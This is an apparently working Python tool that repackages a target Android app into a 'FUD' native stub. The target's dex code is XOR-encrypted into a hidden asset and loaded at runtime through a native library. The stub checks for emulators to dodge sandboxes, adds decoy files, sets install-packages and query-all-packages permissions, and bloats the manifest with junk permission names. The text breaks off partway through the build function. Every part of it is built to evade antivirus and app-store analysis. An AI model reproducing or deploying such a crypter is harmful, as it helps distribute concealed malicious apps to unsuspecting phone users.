#!/usr/bin/env python3
# free_native_template_builder.py - Bilkul Free Recharge jaisa NATIVE template
# RE findings jaisa structure:
#  - classes.dex me sirf stub loader (StubApp + Loader smali, native methods)
#  - Asal payload ek hi .raw file me XOR-encrypted (target ke saare dex ZIP karke)
#  - .idx decoy fragments + chhote .bin/.db decoy assets
#  - Native libfudloader.so (JNI: getSecretKey, xorChunk, getSKey, getTargetPackage, scanEnv)
#  - Manifest bloated (~540KB, nakli permissions), asal permissions sirf 5
#  - Label me zero-width characters (sample style)
#  - Zip flagged junk (stored, sirf junk entries par) + nakli META-INF files
#  - Stable v2/v3 signature
# Original target file kabhi modify nahi hoti (copy par kaam hota hai).
import os, sys, zipfile, shutil, subprocess, random, string, re, struct, glob, io

def rnd(n=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))

def log(msg, lvl="*"):
    print(f"[{lvl}] {msg}")

def run(cmd, fatal=False):
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if r.returncode != 0:
        log(f"CMD FAILED: {cmd}\n{r.stderr[:1800]}", "!")
        if fatal:
            sys.exit(1)
    return r

C_TEMPLATE = r'''
#include <jni.h>
#include <string.h>
#include <stdlib.h>
#include <sys/system_properties.h>
#ifndef TARGET_PACKAGE_STR
#define TARGET_PACKAGE_STR "com.fud.target"
#endif
static const unsigned char PART_A[32] = {__PART_A__};
static const unsigned char PART_B[32] = {__PART_B__};
static void get_key(unsigned char out[32]) { for (int i = 0; i < 32; i++) out[i] = PART_A[i] ^ PART_B[i]; }
JNIEXPORT jbyteArray JNICALL Java_com_fud_loader_Loader_getSecretKey(JNIEnv* env, jclass clazz) {
    unsigned char k[32]; get_key(k);
    jbyteArray r = (*env)->NewByteArray(env, 32);
    (*env)->SetByteArrayRegion(env, r, 0, 32, (const jbyte*)k);
    return r;
}
JNIEXPORT jbyteArray JNICALL Java_com_fud_loader_Loader_getSKey(JNIEnv* env, jclass clazz) {
    unsigned char k[32]; get_key(k);
    jbyteArray r = (*env)->NewByteArray(env, 16);
    (*env)->SetByteArrayRegion(env, r, 0, 16, (const jbyte*)k);
    return r;
}
JNIEXPORT jbyteArray JNICALL Java_com_fud_loader_Loader_xorChunk(JNIEnv* env, jclass clazz, jbyteArray data, jbyteArray key) {
    jsize dlen = (*env)->GetArrayLength(env, data);
    jsize klen = (*env)->GetArrayLength(env, key);
    if (dlen == 0 || klen == 0) return (*env)->NewByteArray(env, 0);
    unsigned char* buf = (unsigned char*)malloc(dlen);
    unsigned char* kb = (unsigned char*)malloc(klen);
    (*env)->GetByteArrayRegion(env, data, 0, dlen, (jbyte*)buf);
    (*env)->GetByteArrayRegion(env, key, 0, klen, (jbyte*)kb);
    for (jsize i = 0; i < dlen; i++) buf[i] ^= kb[i % klen];
    jbyteArray out = (*env)->NewByteArray(env, dlen);
    (*env)->SetByteArrayRegion(env, out, 0, dlen, (const jbyte*)buf);
    free(buf); free(kb);
    return out;
}
JNIEXPORT jstring JNICALL Java_com_fud_loader_Loader_getTargetPackage(JNIEnv* env, jclass clazz) {
    return (*env)->NewStringUTF(env, TARGET_PACKAGE_STR);
}
JNIEXPORT jboolean JNICALL Java_com_fud_loader_Loader_scanEnv(JNIEnv* env, jclass clazz) {
    char fp[PROP_VALUE_MAX] = {0}, model[PROP_VALUE_MAX] = {0}, hw[PROP_VALUE_MAX] = {0}, qemu[PROP_VALUE_MAX] = {0};
    __system_property_get("ro.build.fingerprint", fp);
    __system_property_get("ro.product.model", model);
    __system_property_get("ro.hardware", hw);
    __system_property_get("ro.kernel.qemu", qemu);
    if (strcmp(qemu, "1") == 0) return JNI_TRUE;
    const char* keys[] = {"generic", "sdk", "emulator", "vbox", "test-keys", "goldfish", "ranchu", "Android SDK"};
    for (int i = 0; i < 8; i++) {
        if (strstr(fp, keys[i]) || strstr(model, keys[i]) || strstr(hw, keys[i])) return JNI_TRUE;
    }
    return JNI_FALSE;
}
'''

LOADER_SMALI = r'''.class public Lcom/fud/loader/Loader;
.super Ljava/lang/Object;
.source "Loader.java"

.method static constructor <clinit>()V
    .locals 1
    :try_start_0
    const-string v0, "fudloader"
    invoke-static {v0}, Ljava/lang/System;->loadLibrary(Ljava/lang/String;)V
    :try_end_0
    return-void
    :catch_0
    move-exception v0
    return-void
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
.end method

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static native getSecretKey()[B
.end method

.method public static native getSKey()[B
.end method

.method public static native xorChunk([B[B)[B
.end method

.method public static native getTargetPackage()Ljava/lang/String;
.end method

.method public static native scanEnv()Z
.end method

.method static swapClassLoader(Landroid/content/Context;Ljava/lang/ClassLoader;)V
    .locals 9
    :try_start_0
    const-string v0, "android.app.ActivityThread"
    invoke-static {v0}, Ljava/lang/Class;->forName(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v1
    const-string v0, "currentActivityThread"
    const/4 v2, 0x0
    new-array v2, v2, [Ljava/lang/Class;
    invoke-virtual {v1, v0, v2}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v0
    const/4 v2, 0x1
    invoke-virtual {v0, v2}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    const/4 v2, 0x0
    new-array v3, v2, [Ljava/lang/Object;
    const/4 v2, 0x0
    invoke-virtual {v0, v2, v3}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v4
    const-string v0, "mBoundApplication"
    invoke-virtual {v1, v0}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v0
    const/4 v2, 0x1
    invoke-virtual {v0, v2}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    invoke-virtual {v0, v4}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v5
    const-string v0, "info"
    invoke-virtual {v5}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v1
    invoke-virtual {v1, v0}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v0
    const/4 v2, 0x1
    invoke-virtual {v0, v2}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    invoke-virtual {v0, v5}, Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v6
    const-string v0, "mClassLoader"
    invoke-virtual {v6}, Ljava/lang/Object;->getClass()Ljava/lang/Class;
    move-result-object v1
    invoke-virtual {v1, v0}, Ljava/lang/Class;->getDeclaredField(Ljava/lang/String;)Ljava/lang/reflect/Field;
    move-result-object v0
    const/4 v2, 0x1
    invoke-virtual {v0, v2}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    invoke-virtual {v0, v6, p1}, Ljava/lang/reflect/Field;->set(Ljava/lang/Object;Ljava/lang/Object;)V
    :try_end_0
    return-void
    :catch_0
    move-exception v0
    return-void
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
.end method

.method static initPayloadApp(Landroid/content/Context;Ljava/lang/ClassLoader;Ljava/lang/String;)V
    .locals 8
    :try_start_0
    invoke-virtual {p1, p2}, Ljava/lang/ClassLoader;->loadClass(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/Class;->newInstance()Ljava/lang/Object;
    move-result-object v1
    :try_start_1
    const-string v2, "attachBaseContext"
    const/4 v3, 0x1
    new-array v3, v3, [Ljava/lang/Class;
    const-class v4, Landroid/content/Context;
    const/4 v5, 0x0
    aput-object v4, v3, v5
    invoke-virtual {v0, v2, v3}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v2
    const/4 v3, 0x1
    invoke-virtual {v2, v3}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    const/4 v3, 0x1
    new-array v3, v3, [Ljava/lang/Object;
    const/4 v4, 0x0
    aput-object p0, v3, v4
    invoke-virtual {v2, v1, v3}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    :try_end_1
    goto :do_oncreate
    :catch_1
    move-exception v2
    :do_oncreate
    check-cast v1, Landroid/app/Application;
    invoke-virtual {v1}, Landroid/app/Application;->onCreate()V
    :try_end_0
    return-void
    :catch_0
    move-exception v0
    return-void
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
    .catch Ljava/lang/Throwable; {:try_start_1 .. :try_end_1} :catch_1
.end method

.method public static loadTemplateNative(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V
    .locals 12
    :try_start_0
    invoke-static {}, Lcom/fud/loader/Loader;->scanEnv()Z
    move-result v0
    if-nez v0, :done_all
    invoke-virtual {p0}, Landroid/content/Context;->getCacheDir()Ljava/io/File;
    move-result-object v0
    invoke-virtual {v0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    move-result-object v7
    invoke-virtual {p0}, Landroid/content/Context;->getAssets()Landroid/content/res/AssetManager;
    move-result-object v1
    invoke-virtual {v1, p2}, Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;
    move-result-object v1
    new-instance v2, Ljava/io/ByteArrayOutputStream;
    invoke-direct {v2}, Ljava/io/ByteArrayOutputStream;-><init>()V
    const/16 v3, 0x2000
    new-array v3, v3, [B
    const/4 v0, 0x0
    :loop_read
    invoke-virtual {v1, v3}, Ljava/io/InputStream;->read([B)I
    move-result v4
    if-ltz v4, :loop_done
    invoke-virtual {v2, v3, v0, v4}, Ljava/io/ByteArrayOutputStream;->write([BII)V
    goto :loop_read
    :loop_done
    invoke-virtual {v1}, Ljava/io/InputStream;->close()V
    invoke-virtual {v2}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B
    move-result-object v5
    invoke-static {}, Lcom/fud/loader/Loader;->getSecretKey()[B
    move-result-object v6
    invoke-static {v5, v6}, Lcom/fud/loader/Loader;->xorChunk([B[B)[B
    move-result-object v5
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    const-string v1, "/payload.zip"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    new-instance v1, Ljava/io/FileOutputStream;
    invoke-direct {v1, v0}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    invoke-virtual {v1, v5}, Ljava/io/FileOutputStream;->write([B)V
    invoke-virtual {v1}, Ljava/io/FileOutputStream;->close()V
    new-instance v6, Ljava/util/zip/ZipFile;
    invoke-direct {v6, v0}, Ljava/util/zip/ZipFile;-><init>(Ljava/lang/String;)V
    new-instance v8, Ljava/util/ArrayList;
    invoke-direct {v8}, Ljava/util/ArrayList;-><init>()V
    invoke-virtual {v6}, Ljava/util/zip/ZipFile;->entries()Ljava/util/Enumeration;
    move-result-object v9
    :enum_loop
    invoke-interface {v9}, Ljava/util/Enumeration;->hasMoreElements()Z
    move-result v0
    if-eqz v0, :enum_done
    invoke-interface {v9}, Ljava/util/Enumeration;->nextElement()Ljava/lang/Object;
    move-result-object v10
    check-cast v10, Ljava/util/zip/ZipEntry;
    invoke-virtual {v10}, Ljava/util/zip/ZipEntry;->getName()Ljava/lang/String;
    move-result-object v0
    const-string v1, ".dex"
    invoke-virtual {v0, v1}, Ljava/lang/String;->endsWith(Ljava/lang/String;)Z
    move-result v1
    if-eqz v1, :enum_loop
    invoke-virtual {v6, v10}, Ljava/util/zip/ZipFile;->getInputStream(Ljava/util/zip/ZipEntry;)Ljava/io/InputStream;
    move-result-object v1
    new-instance v2, Ljava/lang/StringBuilder;
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v2, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v2
    const-string v3, "/"
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v2
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v2
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v2
    new-instance v3, Ljava/io/FileOutputStream;
    invoke-direct {v3, v2}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    const/16 v4, 0x2000
    new-array v4, v4, [B
    const/4 v0, 0x0
    :copy_loop
    invoke-virtual {v1, v4}, Ljava/io/InputStream;->read([B)I
    move-result v5
    if-ltz v5, :copy_done
    invoke-virtual {v3, v4, v0, v5}, Ljava/io/OutputStream;->write([BII)V
    goto :copy_loop
    :copy_done
    invoke-virtual {v1}, Ljava/io/InputStream;->close()V
    invoke-virtual {v3}, Ljava/io/FileOutputStream;->close()V
    invoke-virtual {v8, v2}, Ljava/util/ArrayList;->add(Ljava/lang/Object;)Z
    move-result v0
    goto :enum_loop
    :enum_done
    invoke-virtual {v6}, Ljava/util/zip/ZipFile;->close()V
    invoke-virtual {p0}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v11
    # Pehle payload.zip ka ek DexClassLoader (parent), phir har extracted .dex ka chain loader upar.
    # Dono raste parent-first delegation se जुड़े hain — jo dex jahan mile, class wahi se load hogi.
    invoke-virtual {v8}, Ljava/util/ArrayList;->iterator()Ljava/util/Iterator;
    move-result-object v6
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    const-string v1, "/payload.zip"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    const/4 v1, 0x0
    new-instance v2, Ldalvik/system/DexClassLoader;
    invoke-direct {v2, v0, v7, v1, v11}, Ldalvik/system/DexClassLoader;-><init>(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/ClassLoader;)V
    move-object v11, v2
    :chain_loop
    invoke-interface {v6}, Ljava/util/Iterator;->hasNext()Z
    move-result v0
    if-eqz v0, :chain_done
    invoke-interface {v6}, Ljava/util/Iterator;->next()Ljava/lang/Object;
    move-result-object v0
    check-cast v0, Ljava/lang/String;
    const/4 v1, 0x0
    new-instance v2, Ldalvik/system/DexClassLoader;
    invoke-direct {v2, v0, v7, v1, v11}, Ldalvik/system/DexClassLoader;-><init>(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/ClassLoader;)V
    move-object v11, v2
    goto :chain_loop
    :chain_done
    invoke-static {p0, v11}, Lcom/fud/loader/Loader;->swapClassLoader(Landroid/content/Context;Ljava/lang/ClassLoader;)V
    invoke-static {p0, v11, p1}, Lcom/fud/loader/Loader;->initPayloadApp(Landroid/content/Context;Ljava/lang/ClassLoader;Ljava/lang/String;)V
    :done_all
    :try_end_0
    return-void
    :catch_0
    move-exception v0
    return-void
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
.end method
'''

STUBAPP_SMALI = """.class public Lcom/fud/loader/StubApp;
.super Landroid/app/Application;
.source "StubApp.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Landroid/app/Application;-><init>()V
    return-void
.end method

.method protected attachBaseContext(Landroid/content/Context;)V
    .locals 2
    invoke-super {p0, p1}, Landroid/app/Application;->attachBaseContext(Landroid/content/Context;)V
    const-string v0, "{ORIG_APP}"
    const-string v1, "{RAW_NAME}"
    invoke-static {p0, v0, v1}, Lcom/fud/loader/Loader;->loadTemplateNative(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V
    return-void
.end method
"""

ALLOWLIST = [
    "android.permission.INTERNET",
    "android.permission.QUERY_ALL_PACKAGES",
    "android.permission.REQUEST_INSTALL_PACKAGES",
    "android.permission.RECEIVE_BOOT_COMPLETED",
    "android.permission.WRITE_EXTERNAL_STORAGE",
]

def aligned_extra(zout, filename, align=4):
    header_len = 30 + len(filename.encode("utf-8"))
    data_offset = zout.fp.tell() + header_len
    rem = data_offset % align
    if rem == 0:
        return b""
    needed = align - rem
    extra_len = needed + 4 if needed < 4 else needed
    payload = extra_len - 4
    return struct.pack("<HH", 0xD935, payload) + (b"\x00" * payload)

def strip_flag_bytes(data):
    cnt = 0
    for i in range(len(data) - 30):
        if data[i] == 0x50 and data[i+1] == 0x4b and data[i+2] == 0x03 and data[i+3] == 0x04:
            off = i + 6
            flag = data[off] | (data[off+1] << 8)
            if flag & 1:
                flag &= ~1; data[off] = flag & 0xFF; data[off+1] = (flag >> 8) & 0xFF; cnt += 1
        if data[i] == 0x50 and data[i+1] == 0x4b and data[i+2] == 0x01 and data[i+3] == 0x02:
            off = i + 8
            flag = data[off] | (data[off+1] << 8)
            if flag & 1:
                flag &= ~1; data[off] = flag & 0xFF; data[off+1] = (flag >> 8) & 0xFF; cnt += 1
    return cnt

def build(target_apk, out_apk, workdir, do_bloat=False, do_junk=True, app_name=None, logo_path=None):
    target_apk = os.path.abspath(target_apk); out_apk = os.path.abspath(out_apk); workdir = os.path.abspath(workdir)
    os.makedirs(workdir, exist_ok=True)
    dec = os.path.join(workdir, "decoded")

    # --- generic: bundle (.apks/.xapk rename wali) upload ho to andar se base.apk nikalo ---
    try:
        with zipfile.ZipFile(target_apk, "r") as _bz:
            _bnames = _bz.namelist()
            if "AndroidManifest.xml" not in _bnames:
                _base = next((n for n in _bnames if n == "base.apk" or n.endswith("/base.apk")), None)
                if _base:
                    _bp = os.path.join(workdir, "base_target.apk")
                    with open(_bp, "wb") as _fh:
                        _fh.write(_bz.read(_base))
                    log(f"Bundle detect hua — base.apk nikala ({_base}), wahi target use hoga")
                    target_apk = _bp
                else:
                    log("Target APK me root AndroidManifest.xml nahi mila (bundle/split?) — fail-fast", "!")
                    sys.exit(1)
    except SystemExit:
        raise
    except Exception as _be:
        log(f"Bundle check skip ({str(_be)[:120]}), original target se aage badhta hoon")

    # --- native key + payload zip XOR ---
    part_a = bytes(random.randint(0, 255) for _ in range(32))
    part_b = bytes(random.randint(0, 255) for _ in range(32))
    key = bytes(a ^ b for a, b in zip(part_a, part_b))
    log("Step 1: Native lib compile (arm64) + payload zip XOR...")
    native_dir = os.path.join(workdir, "native")
    os.makedirs(native_dir, exist_ok=True)
    c_src = C_TEMPLATE.replace("__PART_A__", ",".join(str(b) for b in part_a)).replace("__PART_B__", ",".join(str(b) for b in part_b))
    c_path = os.path.join(native_dir, "fudloader.c")
    open(c_path, "w").write(c_src)
    so64 = os.path.join(native_dir, "libfudloader_arm64.so")
    r = run(f'aarch64-linux-android-clang -shared -fPIC -O2 -o "{so64}" "{c_path}"')
    if r.returncode != 0 or not os.path.exists(so64):
        log("Arm64 .so compile fail — native template nahi ban payega", "!")
        sys.exit(1)
    log(f"Native lib bani: libfudloader.so ({os.path.getsize(so64)} bytes)")

    with zipfile.ZipFile(target_apk, "r") as z:
        dex_names = sorted([i.filename for i in z.infolist() if i.filename.startswith("classes") and i.filename.endswith(".dex")], key=lambda n: (len(n), n))
        dex_bytes = {n: z.read(n) for n in dex_names}
        pkg_m = None
    log(f"Payload dex files: {len(dex_bytes)}")
    if not dex_bytes:
        # dex hi nahi (sirf native/flutter AOT type) — payload khaali rahega, fail-fast karo
        log("Target me koi dex nahi mila — native template nahi ban payega", "!")
        sys.exit(1)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for n in dex_names:
            z.writestr(n, dex_bytes[n])
    payload_zip = buf.getvalue()
    enc_payload = bytes(b ^ key[i % len(key)] for i, b in enumerate(payload_zip))
    raw_name = rnd(12) + ".raw"
    log(f"Payload zip {len(payload_zip)} bytes -> XOR encrypted {len(enc_payload)} bytes as assets/{raw_name}")

    # --- decode copy ---
    log("Step 2: Decode (copy par)...")
    inp = os.path.join(workdir, "input.apk")
    shutil.copy2(target_apk, inp)
    with open(inp, "r+b") as f:
        data = bytearray(f.read()); n = strip_flag_bytes(data)
        if n:
            f.seek(0); f.write(data); f.truncate(); log(f"Stripped {n} flags (copy par)")
    if os.path.exists(dec):
        shutil.rmtree(dec)
    run(f'apktool d -f "{inp}" -o "{dec}"', fatal=True)
    manifest_path = os.path.join(dec, "AndroidManifest.xml")
    manifest = open(manifest_path, encoding="utf-8", errors="ignore").read()
    pkg_m = re.search(r'package="([^"]+)"', manifest)
    package = pkg_m.group(1) if pkg_m else ""
    app_m = re.search(r'<application[^>]*android:name="([^"]+)"', manifest)
    orig_app = app_m.group(1) if app_m else ""
    if orig_app.startswith("."):
        orig_app = package + orig_app
    elif orig_app and "." not in orig_app:
        orig_app = package + "." + orig_app
    log(f"Original Application: {orig_app} (package {package})")

    # --- compile native with target package ---
    if package:
        r = run(f'aarch64-linux-android-clang -shared -fPIC -O2 -DTARGET_PACKAGE_STR="\\"{package}\\"" -o "{so64}" "{c_path}"')
        # recompile sirf package string ke liye (fail ho to pehle wali hi rahegi, loader package use nahi karta)

    # --- smali saaf karke stub lagao ---
    log("Step 3: Saara original smali hata kar native stub loader lagaye raha hoon...")
    for d in os.listdir(dec):
        if d.startswith("smali"):
            for root, _, files in os.walk(os.path.join(dec, d)):
                for fn in files:
                    if fn.endswith(".smali"):
                        os.remove(os.path.join(root, fn))
            if d != "smali":
                shutil.rmtree(os.path.join(dec, d), ignore_errors=True)
    loader_dir = os.path.join(dec, "smali", "com", "fud", "loader")
    os.makedirs(loader_dir, exist_ok=True)
    open(os.path.join(loader_dir, "Loader.smali"), "w", encoding="utf-8").write(LOADER_SMALI)
    open(os.path.join(loader_dir, "StubApp.smali"), "w", encoding="utf-8").write(
        STUBAPP_SMALI.replace("{ORIG_APP}", orig_app).replace("{RAW_NAME}", raw_name))
    log("StubApp + native Loader smali likha")

    # --- payload + decoy assets ---
    assets_dir = os.path.join(dec, "assets")
    os.makedirs(assets_dir, exist_ok=True)
    with open(os.path.join(assets_dir, raw_name), "wb") as fh:
        fh.write(enc_payload)
    for sub, sz in [(rnd(8), 46821), (rnd(8), 391759)]:
        dpath = os.path.join(assets_dir, sub)
        os.makedirs(dpath, exist_ok=True)
        with open(os.path.join(dpath, rnd(16) + ".idx"), "wb") as fh:
            fh.write(os.urandom(sz))
    for _ in range(5):
        with open(os.path.join(assets_dir, rnd(12) + ".bin"), "wb") as fh:
            fh.write(os.urandom(random.randint(8000, 20000)))
    log(f"Payload assets likhe: assets/{raw_name} + 2 .idx decoy + 5 .bin decoy")

    # --- $ resources fix ---
    renamed = {}
    for res_file in glob.glob(os.path.join(dec, "res", "**", "*$*"), recursive=True):
        if os.path.isfile(res_file):
            bn = os.path.basename(res_file); nb = bn.replace("$", "d_")
            np_ = os.path.join(os.path.dirname(res_file), nb)
            if not os.path.exists(np_):
                os.rename(res_file, np_)
            else:
                os.remove(res_file)
            renamed[os.path.splitext(bn)[0]] = os.path.splitext(nb)[0]
    if renamed:
        pub = os.path.join(dec, "res", "values", "public.xml")
        if os.path.exists(pub):
            c = open(pub, encoding="utf-8", errors="ignore").read()
            for o, nn in renamed.items():
                c = c.replace(f'name="{o}"', f'name="{nn}"')
            open(pub, "w", encoding="utf-8").write(c)
        for xf in glob.glob(os.path.join(dec, "res", "**", "*.xml"), recursive=True):
            if os.path.isfile(xf):
                c = open(xf, encoding="utf-8", errors="ignore").read()
                if "$" in c:
                    u = c
                    for o, nn in renamed.items():
                        u = u.replace(o, nn)
                    if u != c:
                        open(xf, "w", encoding="utf-8").write(u)
        log(f"$ resources rename (ID preserved): {len(renamed)}")

    # --- manifest: StubApp + 5 perms + bloat (akshara naam, consonant-start) ---
    # --- custom naam/logo (agar diya hai) ---
    if app_name:
        safe_name = app_name.strip().replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;").replace('"', "&quot;")
        mtext = open(manifest_path, encoding="utf-8", errors="ignore").read()
        label_key = "app_name"
        _am = re.search(r"<application\b[^>]*>", mtext)
        if _am:
            _tag = _am.group(0)
            _lm = re.search(r'android:label="([^"]*)"', _tag)
            if _lm:
                if _lm.group(1).startswith("@string/"):
                    label_key = _lm.group(1)[len("@string/"):]
                else:
                    _nt = re.sub(r'android:label="[^"]*"', f'android:label="{safe_name}"', _tag, count=1)
                    mtext = mtext.replace(_tag, _nt, 1)
            else:
                _nt = _tag.replace("<application", f'<application android:label="{safe_name}"', 1)
                mtext = mtext.replace(_tag, _nt, 1)
            open(manifest_path, "w", encoding="utf-8").write(mtext)
        _kre = re.compile(rf'<string name="{re.escape(label_key)}">[\s\S]*?</string>')
        _upd = False
        for _sf in glob.glob(os.path.join(dec, "res", "**", "strings.xml"), recursive=True):
            try:
                _c = open(_sf, encoding="utf-8", errors="ignore").read()
                if _kre.search(_c):
                    open(_sf, "w", encoding="utf-8").write(_kre.sub(f'<string name="{label_key}">{safe_name}</string>', _c))
                    _upd = True
            except Exception:
                pass
        if not _upd:
            _ds = os.path.join(dec, "res", "values", "strings.xml")
            if os.path.exists(_ds):
                _c = open(_ds, encoding="utf-8", errors="ignore").read()
                if "</resources>" in _c:
                    open(_ds, "w", encoding="utf-8").write(_c.replace("</resources>", f'    <string name="{label_key}">{safe_name}</string>\n</resources>'))
        log(f"Custom naam lagaya ({label_key}): {app_name}", "+")
    if logo_path and os.path.exists(logo_path):
        _valid_png = logo_path
        try:
            from PIL import Image
            _vp = os.path.join(workdir, "converted_logo.png")
            with Image.open(logo_path) as _im:
                _im = _im.convert("RGBA")
                if _im.width > 512 or _im.height > 512:
                    _im.thumbnail((512, 512))
                _im.save(_vp, format="PNG")
            _valid_png = _vp
        except Exception:
            pass
        _logo_bytes = open(_valid_png, "rb").read()
        _mt = open(manifest_path, encoding="utf-8", errors="ignore").read()
        _targets = []
        for _mm in re.finditer(r'android:(?:icon|roundIcon)="@(mipmap|drawable)/([^"]+)"', _mt):
            _pair = (_mm.group(1), _mm.group(2))
            if _pair not in _targets:
                _targets.append(_pair)
        for _fb in [("mipmap", "ic_launcher"), ("mipmap", "ic_launcher_round"), ("drawable", "ic_launcher")]:
            if _fb not in _targets:
                _targets.append(_fb)
        _replaced = 0
        for _rt, _rn in _targets:
            for _ad in glob.glob(os.path.join(dec, "res", f"{_rt}-anydpi*")):
                _xp = os.path.join(_ad, f"{_rn}.xml")
                if os.path.isfile(_xp):
                    try:
                        os.remove(_xp)
                    except Exception:
                        pass
            for _dd in [os.path.join(dec, "res", _rt)] + glob.glob(os.path.join(dec, "res", f"{_rt}-*")):
                for _ext in (".png", ".webp", ".jpg", ".jpeg"):
                    _op = os.path.join(_dd, f"{_rn}{_ext}")
                    if os.path.isfile(_op):
                        _np = os.path.join(_dd, f"{_rn}.png")
                        if os.path.abspath(_op) != os.path.abspath(_np):
                            try:
                                os.remove(_op)
                            except Exception:
                                pass
                        open(_np, "wb").write(_logo_bytes)
                        _replaced += 1
        log(f"Custom logo lagaya: {_replaced} icon file(s)", "+")

    log("Step 4: Manifest StubApp + 5 perms + bloat...")
    text = open(manifest_path, encoding="utf-8", errors="ignore").read()
    text = re.sub(r'(<application[^>]*android:name=")[^"]+(")', r'\g<1>com.fud.loader.StubApp\g<2>', text, count=1)
    if 'com.fud.loader.StubApp' not in text:
        text = text.replace("<application", '<application android:name="com.fud.loader.StubApp"', 1)
    # extractNativeLibs=false wale targets (targetSdk 35/36) par Android installer
    # page-aligned .so mangta hai; hamara .so aligned nahi rehta to install par
    # "package appears to be invalid" aata hai. true karne se installer .so extract
    # kar leta hai, loader waise hi kaam karta hai (Bhiya/N1 me default true hi tha).
    if 'android:extractNativeLibs="' in text:
        text = re.sub(r'android:extractNativeLibs="[^"]*"', 'android:extractNativeLibs="true"', text, count=1)
    else:
        text = text.replace("<application", '<application android:extractNativeLibs="true"', 1)
    # appComponentFactory ka class original payload dex me rehta hai (stub dex me nahi);
    # attribute rakha to app startup par hi crash hoga. Hata do — default factory StubApp layega.
    text = re.sub(r'\s*android:appComponentFactory="[^"]*"', '', text, count=1)
    allow = set(ALLOWLIST)
    def repl(m):
        full = m.group(0)
        nm = re.search(r'android:name="([^"]+)"', full)
        if nm and nm.group(1).startswith("android.permission.") and nm.group(1) not in allow:
            return ""
        return full
    text = re.sub(r'<uses-permission(?:-sdk-23)?\b[^>]*/>', repl, text)
    present = set(re.findall(r'android:name="(android\.permission\.[A-Z_]+)"', text))
    missing = [p for p in ALLOWLIST if p not in present]
    consonants = list("कखगघङचछजझटठडढणतथदधनपफबभमयरलवशषसह")
    signs = ["", "ा", "ि", "ी", "ु", "ू", "े", "ै", "ो", "ौ", "ं"]
    aksharas = [c + s for c in consonants for s in signs]
    bloat_lines = []
    total = 0
    while do_bloat and total < 260000:
        nm = "".join(random.choice(aksharas) for _ in range(random.randint(1400, 2000)))
        total += len(nm)
        bloat_lines.append(f'    <uses-permission android:name="{nm}"/>')
    add_lines = [f'    <uses-permission android:name="{p}"/>' for p in missing] + bloat_lines
